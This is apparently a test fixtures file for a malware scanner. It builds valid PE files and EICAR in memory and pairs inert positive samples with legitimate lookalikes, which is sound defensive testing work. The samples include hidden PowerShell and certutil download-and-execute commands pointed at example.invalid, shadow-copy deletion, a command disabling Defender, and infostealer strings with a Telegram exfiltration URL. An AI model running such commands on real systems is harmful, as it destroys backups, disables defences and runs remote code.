"""Shared test fixtures. Everything here is harmless.

* EICAR is assembled at runtime from two halves and only ever scanned from memory,
  never written to disk, so Microsoft Defender has nothing to quarantine (issue #11).
* make_pe() builds small, VALID PE32+ files that pefile parses for real, so structural
  tests exercise actual parsing instead of pretending (issue #15).
* "Indicator" fixtures only CONTAIN words that rules look for. They do nothing.
"""
import pathlib
import struct
import sys
import tempfile
import unittest

ROOT = pathlib.Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))

from sentinel import scanner as S  # noqa: E402

EICAR = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$" + b"EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
EICAR_SHA = "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f"

TEXT, DATA, RWX = 0x60000020, 0xC0000040, 0xE0000020  # code RX, data RW, code RWX


def _align(n: int, a: int) -> int:
    return (n + a - 1) // a * a


def make_pe(sections=None, overlay: bytes = b"", dll: bool = False) -> bytes:
    """Minimal valid PE32+ (x64). sections = [(name, raw_bytes, characteristics), ...]."""
    sections = sections or [(".text", b"\xc3" + b"\x90" * 511, TEXT)]
    n = len(sections)
    hdr_size = _align(64 + 4 + 20 + 240 + 40 * n, 0x200)
    dos = bytearray(64); dos[0:2] = b"MZ"; struct.pack_into("<I", dos, 60, 64)
    raw_ptr, va, table, body = hdr_size, 0x1000, b"", b""
    for name, data, ch in sections:
        rs = _align(len(data), 0x200)
        table += struct.pack("<8sIIIIIIHHI", name.encode()[:8], max(len(data), 1), va, rs, raw_ptr, 0, 0, 0, 0, ch)
        body += data + b"\x00" * (rs - len(data))
        raw_ptr += rs; va += _align(max(len(data), 1), 0x1000)
    coff = struct.pack("<HHIIIHH", 0x8664, n, 0x5F5E100, 0, 0, 240, 0x2022 if dll else 0x0022)
    opt = struct.pack("<HBBIIIII", 0x20B, 14, 0, 0x200, 0, 0, 0x1000, 0x1000)
    opt += struct.pack("<QIIHHHHHHIIIIHHQQQQII", 0x140000000, 0x1000, 0x200, 6, 0, 0, 0, 6, 0, 0,
                       va, hdr_size, 0, 3, 0x8160, 0x100000, 0x1000, 0x100000, 0x1000, 0, 16)
    opt += b"\x00" * (16 * 8)
    head = bytes(dos) + b"PE\x00\x00" + coff + opt + table
    return head + b"\x00" * (hdr_size - len(head)) + body + overlay


def pe_with_strings(*strings: bytes, wide: bool = False) -> bytes:
    blob = b"\x00".join(s.decode("latin-1").encode("utf-16le") if wide else s for s in strings)
    return make_pe([(".text", b"\xc3" * 512, TEXT), (".rdata", blob or b"\x00", 0x40000040)])


STEALER_STRINGS = [b"Login Data", b"Local State", b"logins.json", b"CryptUnprotectData",
                   b"https://api.telegram.org/botX/sendDocument", b"wallet.dat", b"Exodus",
                   b"Electrum", b"discord", b"Local Storage\\leveldb"]
STEALER = pe_with_strings(*STEALER_STRINGS)
WEAK = pe_with_strings(b"NtUnmapViewOfSection", b"WriteProcessMemory", b"SetThreadContext", b"ResumeThread")
CLEAN_PE = make_pe()


class Base(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.dir = pathlib.Path(self.tmp.name)
        self.home = self.dir / "home"
        self.home.mkdir()

    def tearDown(self):
        self.tmp.cleanup()

    def scanner(self):
        return S.Scanner(self.home, quiet_rules=True)

    def write(self, name, data):
        p = self.dir / name
        p.write_bytes(data)
        return p

    def block(self, data: bytes):
        import hashlib
        with open(self.home / "blocklist.txt", "a") as fh:
            fh.write(hashlib.sha256(data).hexdigest() + "\n")


# ---------------------------------------------------------------- rule fixtures (issue #15)
def W16(t: str) -> bytes:
    return t.encode("utf-16le")


BROWSERS = [b"Google\\Chrome\\User Data", b"Microsoft\\Edge\\User Data",
            b"BraveSoftware\\Brave-Browser\\User Data", b"Opera Software\\Opera Stable"]
RULE_SAMPLES_LNK = b"\x4c\x00\x00\x00\x01\x14\x02\x00" + b"\x00" * 68 + W16("powershell.exe -c iwr https://example.invalid/a")

# One inert POSITIVE sample per bundled rule. Every bundled rule must appear here (checked by a test).
RULE_SAMPLES = {
    "EICAR_Test_File": EICAR,
    "Infostealer_Browser_And_Exfil": pe_with_strings(b"Login Data", b"Local State", b"CryptUnprotectData",
                                                     b"https://api.telegram.org/botX/sendDocument"),
    "Infostealer_Wallet_Sweep": pe_with_strings(b"wallet.dat", b"Exodus", b"Electrum"),
    "Ransomware_Shadow_Copy_Wipe": b"vssadmin delete shadows /all /quiet\r\nwbadmin delete catalog -quiet\r\n"
                                   b"Get-WmiObject Win32_ShadowCopy | Remove-WmiObject",
    "Process_Hollowing_Imports": WEAK,
    "Stealer_AppBound_Encryption_Bypass": pe_with_strings(*BROWSERS, b"app_bound_encrypted_key",
                                                          b"--remote-debugging-port=9222"),
    "Stealer_Multi_Browser_Credential_Sweep": pe_with_strings(*BROWSERS, b"Login Data"),
    "Stealer_Session_Token_Targets": W16("discord\\Local Storage\\leveldb") + W16("Telegram Desktop\\tdata")
                                     + b"Login Data\x00Local State",
    "PS_Download_Execute_Hidden": b"powershell -w hidden -c \"iex (New-Object Net.WebClient).DownloadString('http://example.invalid/x')\"",
    "PS_AMSI_Or_Defender_Tamper": b"Set-MpPreference -DisableRealtimeMonitoring $true",
    "WSH_Downloader": b'var s=new ActiveXObject("WScript.Shell");var x=new ActiveXObject("MSXML2.XMLHTTP");'
                      b'var st=new ActiveXObject("ADODB.Stream");st.SaveToFile(p);s.Run(p);',
    "Batch_LOLBin_Download_Execute": b"certutil -urlcache -split -f http://example.invalid/a.exe %temp%\\a.exe\r\n"
                                     b"start \"\" %temp%\\a.exe",
    "LNK_Launches_Script_From_Web": RULE_SAMPLES_LNK,
}

# Legitimate lookalikes that must NOT match ANY bundled rule.
LEGIT_LOOKALIKES = {
    "scoop installer one-liner": b"irm get.scoop.sh | iex",
    "chocolatey installer one-liner": b"iex ((New-Object System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))",
    "chromium-like binary strings": pe_with_strings(b"--remote-debugging-port", b"Local State", b"User Data", b"headless"),
    "article about ransomware": b"Ransomware often runs vssadmin delete shadows /all and bcdedit /set {default} recoveryenabled no.",
    "single PowerShell shadow-copy command (Gemini's overlap case)":
        b"Get-CimInstance Win32_ShadowCopy | Remove-CimInstance",
    "admin script that checks Defender settings": b"Get-MpPreference | Select DisableRealtimeMonitoring",
    "password manager importing from one browser": pe_with_strings(b"Google\\Chrome\\User Data", b"Login Data", b"Local State"),
    "normal shortcut": b"\x4c\x00\x00\x00\x01\x14\x02\x00" + b"\x00" * 68 + W16("C:\\Program Files\\App\\app.exe"),
    "security notes mentioning AMSI": b"AMSI (AmsiScanBuffer) lets antivirus inspect scripts. See Microsoft docs.",
    "debugger-like single API": pe_with_strings(b"WriteProcessMemory", b"ReadProcessMemory"),
}
